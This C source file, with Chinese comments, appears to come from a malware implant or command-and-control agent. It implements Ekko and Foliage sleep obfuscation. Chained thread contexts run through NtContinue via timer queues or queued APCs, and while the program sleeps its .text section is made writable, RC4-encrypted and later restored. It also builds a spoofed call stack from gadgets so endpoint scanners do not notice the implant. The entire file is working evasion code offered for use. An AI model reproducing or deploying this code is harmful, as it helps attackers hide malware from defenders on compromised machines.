#include "SleepObf.h"
#include "Globals.h"
#include "Memory.h"
#include "StackSpoof.h"
#include "Syscalls.h"

/** @brief 加密休眠公共 5 阶段上下文（RW -> 加密 -> 休眠 -> 解密 -> RX） */
typedef struct _SLEEP_CIPHER_CHAIN {
    CONTEXT ProtRW;
    CONTEXT Encode;
    CONTEXT ToSleep;
    CONTEXT Decode;
    CONTEXT ProtRX;
} SLEEP_CIPHER_CHAIN;

/** @brief 生成每次休眠周期独立的 16 字节动态密钥（基于 TSC 与栈地址熵混合） */
static VOID GenerateEphemeralKey(BYTE keyBuf[16]) {
    DWORD64 state = __rdtsc() ^ (DWORD64)(ULONG_PTR)keyBuf ^ 0x9E3779B97F4A7C15ULL;
    for (DWORD i = 0; i < 2; i++) {
        state ^= state >> 12;
        state ^= state << 25;
        state ^= state >> 27;
        DWORD64 val = state * 0x2545F4914F6CDD1DULL;
        for (DWORD b = 0; b < 8; b++) {
            keyBuf[i * 8 + b] = (BYTE)((val >> (b * 8)) & 0xFF);
        }
    }
}

/** @brief 使用 volatile 擦除栈上的临时密钥缓冲 */
static VOID WipeKeyBuffer(volatile BYTE* buf, SIZE_T len) {
    for (SIZE_T i = 0; i < len; i++) {
        buf[i] = 0;
    }
}

/** @brief 基于基准上下文统一构造 5 阶段加解密休眠上下文链 */
static VOID InitSleepCipherChain(
    SLEEP_CIPHER_CHAIN* chain,
    const CONTEXT*      originCtx,
    DWORD               time,
    PUSTRING            textBuf,
    PUSTRING            keyBuf,
    PDWORD              protVal
) {
    MemCopy(&chain->ProtRW, originCtx, sizeof(CONTEXT));
    MemCopy(&chain->Encode, originCtx, sizeof(CONTEXT));
    MemCopy(&chain->ToSleep, originCtx, sizeof(CONTEXT));
    MemCopy(&chain->Decode, originCtx, sizeof(CONTEXT));
    MemCopy(&chain->ProtRX, originCtx, sizeof(CONTEXT));

    chain->ProtRW.Rip = (DWORD64)(ULONG_PTR)API.VirtualProtect;
    chain->ProtRW.Rcx = (DWORD64)(ULONG_PTR)Text.addr;
    chain->ProtRW.Rdx = Text.size;
    chain->ProtRW.R8  = PAGE_READWRITE;
    chain->ProtRW.R9  = (DWORD64)(ULONG_PTR)protVal;

    chain->Encode.Rip = (DWORD64)(ULONG_PTR)API.SystemFunction032;
    chain->Encode.Rcx = (DWORD64)(ULONG_PTR)textBuf;
    chain->Encode.Rdx = (DWORD64)(ULONG_PTR)keyBuf;

    chain->ToSleep.Rip = (DWORD64)(ULONG_PTR)API.WaitForSingleObjectEx;
    chain->ToSleep.Rcx = (DWORD64)(LONG_PTR)-1;
    chain->ToSleep.Rdx = time;
    chain->ToSleep.R8  = FALSE;

    chain->Decode.Rip = (DWORD64)(ULONG_PTR)API.SystemFunction032;
    chain->Decode.Rcx = (DWORD64)(ULONG_PTR)textBuf;
    chain->Decode.Rdx = (DWORD64)(ULONG_PTR)keyBuf;

    chain->ProtRX.Rip = (DWORD64)(ULONG_PTR)API.VirtualProtect;
    chain->ProtRX.Rcx = (DWORD64)(ULONG_PTR)Text.addr;
    chain->ProtRX.Rdx = Text.size;
    chain->ProtRX.R8  = PAGE_EXECUTE_READ;
    chain->ProtRX.R9  = (DWORD64)(ULONG_PTR)protVal;
}

typedef struct _EKKO_CAPTURE_CTX {
    PCONTEXT OutCtx;
    HANDLE   EvtReady;
} EKKO_CAPTURE_CTX;

/** @brief 同步捕获当前计时器线程上下文并在完成后置位事件（避免固定延时竞态） */
static VOID NTAPI CaptureContextCallback(PVOID Parameter, BOOLEAN TimerOrWaitFired) {
    (VOID)TimerOrWaitFired;
    EKKO_CAPTURE_CTX* cap = (EKKO_CAPTURE_CTX*)Parameter;
    if (cap && cap->OutCtx && cap->EvtReady) {
        API.RtlCaptureContext(cap->OutCtx);
        API.NtSetEvent(cap->EvtReady, NULL);
    }
}

/**
 * @brief Ekko 策略：通过 TimerQueue + 同步上下文捕获 + NtContinue 执行加密休眠
 *
 * @note 依赖主映像 .text 期间无其他并发执行线程，且依赖计时器线程回调栈布局（OriginCtx.Rsp -= 8）。
 */
static bool SleepObfEkko(DWORD time) {
    HANDLE hTimerQueue = NULL;
    HANDLE EvtCtxReady = NULL;
    HANDLE EvtAwake = NULL;
    bool   ok = false;

    if (!NT_SUCCESS(API.RtlCreateTimerQueue(&hTimerQueue))) {
        return false;
    }

    if (NT_SUCCESS(CHARON_NT(NtCreateEvent)(&EvtCtxReady, 0x1F0003, NULL, NotificationEvent, FALSE)) &&
        NT_SUCCESS(CHARON_NT(NtCreateEvent)(&EvtAwake, 0x1F0003, NULL, NotificationEvent, FALSE))) {
        CONTEXT          OriginCtx = { 0 };
        HANDLE           hTimer[7] = { 0 };
        EKKO_CAPTURE_CTX cap = { &OriginCtx, EvtCtxReady };

        if (NT_SUCCESS(API.RtlCreateTimer(
                hTimerQueue,
                &hTimer[0],
                CaptureContextCallback,
                &cap,
                0,
                0,
                0x00000020))) {
            DWORD capWait = API.WaitForSingleObjectEx(EvtCtxReady, 5000, FALSE);
            if (capWait == 0) {
                /* 预留 x64 函数调用返回地址槽位，使 NtContinue 恢复后栈帧对齐 */
                OriginCtx.Rsp -= 8;

                DWORD   ProtVal = 0;
                BYTE    keyBytes[16] = { 0 };
                GenerateEphemeralKey(keyBytes);
                USTRING key = { 16, 16, keyBytes };
                USTRING t = { Text.size, Text.size, Text.addr };

                SLEEP_CIPHER_CHAIN chain = { 0 };
                InitSleepCipherChain(&chain, &OriginCtx, time, &t, &key, &ProtVal);

                /* 唤醒回调直接指向 ntdll!NtSetEvent，避免依赖主映像 .text 存根 */
                CONTEXT Awaking = { 0 };
                MemCopy(&Awaking, &OriginCtx, sizeof(CONTEXT));
                Awaking.Rip = (DWORD64)(ULONG_PTR)API.NtSetEvent;
                Awaking.Rcx = (DWORD64)(ULONG_PTR)EvtAwake;
                Awaking.Rdx = 0;

                PCONTEXT timerChain[6] = {
                    &chain.ProtRW, &chain.Encode, &chain.ToSleep, &chain.Decode, &chain.ProtRX, &Awaking
                };

                bool queuedAll = true;
                for (DWORD i = 0; i < 6; i++) {
                    if (!NT_SUCCESS(API.RtlCreateTimer(
                            hTimerQueue,
                            &hTimer[i + 1],
                            (WAITORTIMERCALLBACK)(PVOID)API.NtContinue,
                            timerChain[i],
                            (i + 1) * 100,
                            0,
                            0x00000020))) {
                        queuedAll = false;
                        break;
                    }
                }

                if (queuedAll) {
                    DWORD waitTimeout = (time > 0xFFFF0000U) ? 0xFFFFFFFFU : (time + 5000U);
                    ok = (API.WaitForSingleObjectEx(EvtAwake, waitTimeout, FALSE) == 0);
                }

                /* 删除计时器队列并等待在途回调退出后，再擦除栈上密钥并离开作用域 */
                API.RtlDeleteTimerQueueEx(hTimerQueue, (HANDLE)(LONG_PTR)-1);
                hTimerQueue = NULL;
                WipeKeyBuffer(keyBytes, sizeof(keyBytes));
            }
        }
    }

    if (hTimerQueue) {
        API.RtlDeleteTimerQueueEx(hTimerQueue, (HANDLE)(LONG_PTR)-1);
    }
    if (EvtCtxReady) {
        CHARON_NT(NtClose)(EvtCtxReady);
    }
    if (EvtAwake) {
        CHARON_NT(NtClose)(EvtAwake);
    }
    return ok;
}

/** @brief 在独立栈缓冲顶部自底向上铺设 Moonwalk 合成栈帧链，返回对齐后的初始 RSP */
static DWORD64 BuildSpoofedSleepStack(PVOID stackBase, SIZE_T stackSize) {
    DWORD64 sp = ((DWORD64)(ULONG_PTR)stackBase + stackSize - 0x200) & ~0xFULL;

    if (*(volatile PVOID*)&g_SpoofConfig.GadJmpRbx == NULL) {
        InitSpoofConfig();
    }

    if (*(volatile PVOID*)&g_SpoofConfig.GadJmpRbx != NULL &&
        g_SpoofConfig.SleepRetGadget != NULL &&
        g_SpoofConfig.SleepFrameSize >= 0x28 &&
        (g_SpoofConfig.SleepFrameSize & 0xF) == 8) {
        SPOOF_FRAME frame1 = { g_SpoofConfig.Frame1RetAddr, g_SpoofConfig.Frame1Size };
        if (g_SpoofConfig.Frame1PoolCount > 0) {
            DWORD idx = (DWORD)(__rdtsc() % g_SpoofConfig.Frame1PoolCount);
            frame1 = g_SpoofConfig.Frame1Pool[idx];
        }

        /* 起始偏移设为 16n+8，使加上 NtTestAlert(8B) 与 SleepFrameSize(16k+8) 后最终 RSP % 16 == 8 */
        sp -= 8;

        /* 栈底 0 终止返回地址 -> RtlUserThreadStart -> BaseThreadInitThunk -> Frame1 -> NtTestAlert -> SleepRetGadget */
        sp -= 8;
        *(DWORD64*)(ULONG_PTR)sp = 0;

        sp -= g_SpoofConfig.RtlThreadSize;
        sp -= 8;
        *(DWORD64*)(ULONG_PTR)sp = (DWORD64)(ULONG_PTR)g_SpoofConfig.RtlThreadRet;

        sp -= g_SpoofConfig.BaseThreadSize;
        sp -= 8;
        *(DWORD64*)(ULONG_PTR)sp = (DWORD64)(ULONG_PTR)g_SpoofConfig.BaseThreadRet;

        sp -= frame1.FrameSize;
        sp -= 8;
        *(DWORD64*)(ULONG_PTR)sp = (DWORD64)(ULONG_PTR)frame1.RetAddr;

        sp -= 8;
        *(DWORD64*)(ULONG_PTR)sp = (DWORD64)(ULONG_PTR)API.NtTestAlert;

        sp -= g_SpoofConfig.SleepFrameSize;
        sp -= 8;
        *(DWORD64*)(ULONG_PTR)sp = (DWORD64)(ULONG_PTR)g_SpoofConfig.SleepRetGadget;
        return sp;
    }

    /* 回退：仅压入 NtTestAlert 返回地址 */
    sp -= 8;
    *(DWORD64*)(ULONG_PTR)sp = (DWORD64)(ULONG_PTR)API.NtTestAlert;
    return sp;
}

/**
 * @brief Foliage 策略：通过挂起工作线程 + NtQueueApcThread + NtContinue 执行加密休眠
 *
 * @note 独立申请的 apcStack 位于工作线程 TEB StackBase/StackLimit 之外（实验原型固有特征）；
 *       仅在确认工作线程已退出后才释放 apcStack，避免 Use-After-Free。
 */
static bool SleepObfFoliage(DWORD time) {
    HANDLE EvtSync = NULL;
    HANDLE hThread = NULL;
    PVOID  apcStack = NULL;
    bool   ok = false;
    bool   threadExited = false;

    if (!NT_SUCCESS(CHARON_NT(NtCreateEvent)(&EvtSync, 0x1F0003, NULL, NotificationEvent, FALSE))) {
        return false;
    }

    if (!NT_SUCCESS(CHARON_NT(NtCreateThreadEx)(
            &hThread,
            0x1FFFFF,
            NULL,
            (HANDLE)(LONG_PTR)-1,
            (PVOID)(ULONG_PTR)API.NtTestAlert,
            NULL,
            THREAD_CREATE_FLAGS_CREATE_SUSPENDED,
            0,
            0,
            0,
            NULL))) {
        CHARON_NT(NtClose)(EvtSync);
        return false;
    }

    apcStack = MemAlloc(0x10000);
    if (!apcStack) {
        CHARON_NT(NtTerminateThread)(hThread, 1);
        API.WaitForSingleObjectEx(hThread, 5000, FALSE);
        CHARON_NT(NtClose)(hThread);
        CHARON_NT(NtClose)(EvtSync);
        return false;
    }

    CONTEXT OriginCtx = { 0 };
    OriginCtx.ContextFlags = CONTEXT_FULL;
    BYTE keyBytes[16] = { 0 };

    if (NT_SUCCESS(CHARON_NT(NtGetContextThread)(hThread, &OriginCtx))) {
        /* 在独立 64KB 栈缓冲上铺设 Moonwalk 合成栈帧链，避免 LdrInitializeThunk 覆写 */
        OriginCtx.Rsp = BuildSpoofedSleepStack(apcStack, 0x10000);

        DWORD ProtVal = 0;
        GenerateEphemeralKey(keyBytes);
        USTRING key = { 16, 16, keyBytes };
        USTRING t = { Text.size, Text.size, Text.addr };

        SLEEP_CIPHER_CHAIN chain = { 0 };
        InitSleepCipherChain(&chain, &OriginCtx, time, &t, &key, &ProtVal);

        CONTEXT CtxWait = { 0 };
        MemCopy(&CtxWait, &OriginCtx, sizeof(CONTEXT));
        CtxWait.Rip = (DWORD64)(ULONG_PTR)API.NtWaitForSingleObject;
        CtxWait.Rcx = (DWORD64)(ULONG_PTR)EvtSync;
        CtxWait.Rdx = FALSE;
        CtxWait.R8 = 0;

        CONTEXT CtxExit = { 0 };
        MemCopy(&CtxExit, &OriginCtx, sizeof(CONTEXT));
        CtxExit.Rip = (DWORD64)(ULONG_PTR)API.RtlExitUserThread;
        CtxExit.Rcx = 0;

        PCONTEXT apcChain[7] = {
            &CtxWait, &chain.ProtRW, &chain.Encode, &chain.ToSleep, &chain.Decode, &chain.ProtRX, &CtxExit
        };

        bool queuedAll = true;
        for (DWORD i = 0; i < 7; i++) {
            if (!NT_SUCCESS(CHARON_NT(NtQueueApcThread)(
                    hThread,
                    (PKNORMAL_ROUTINE)(PVOID)API.NtContinue,
                    apcChain[i],
                    NULL,
                    NULL))) {
                queuedAll = false;
                break;
            }
        }

        if (queuedAll && NT_SUCCESS(CHARON_NT(NtAlertResumeThread)(hThread, NULL))) {
            LARGE_INTEGER timeout;
            timeout.QuadPart = -((LONGLONG)time + 5000LL) * 10000LL;
            NTSTATUS waitStatus = CHARON_NT(NtSignalAndWaitForSingleObject)(EvtSync, hThread, FALSE, &timeout);
            if (waitStatus == 0) {
                threadExited = true;
                ok = true;
            }
        }
    }

    if (!threadExited) {
        CHARON_NT(NtTerminateThread)(hThread, 1);
        if (API.WaitForSingleObjectEx(hThread, 5000, FALSE) == 0) {
            threadExited = true;
        }
    }

    WipeKeyBuffer(keyBytes, sizeof(keyBytes));
    CHARON_NT(NtClose)(hThread);
    CHARON_NT(NtClose)(EvtSync);

    /* 仅确认工作线程已终止后再释放其栈缓冲，防止 Use-After-Free */
    if (threadExited && apcStack) {
        MemFree(&apcStack);
    }

    return ok;
}

/**
 * @brief 按指定策略执行 .text 节加密休眠
 *
 * @details 先将 .text 节改为可读写并使用 SystemFunction032（RC4）加密，
 *          休眠指定毫秒后解密并恢复可执行权限，最后同步唤醒或退出。
 *
 * @param[in]  time    休眠时长（毫秒，小于 100 时直接返回 false）
 * @param[in]  method  睡眠混淆策略（SLEEP_OBF_EKKO | SLEEP_OBF_FOLIAGE）
 *
 * @return bool  休眠流程完整同步结束返回 true；参数非法或任一阶段失败返回 false
 */
bool SleepObf(DWORD time, SLEEP_OBF_METHOD method) {
    if (time < 100) {
        return false;
    }

    switch (method) {
    case SLEEP_OBF_EKKO:
        return SleepObfEkko(time);
    case SLEEP_OBF_FOLIAGE:
        return SleepObfFoliage(time);
    default:
        return false;
    }
}
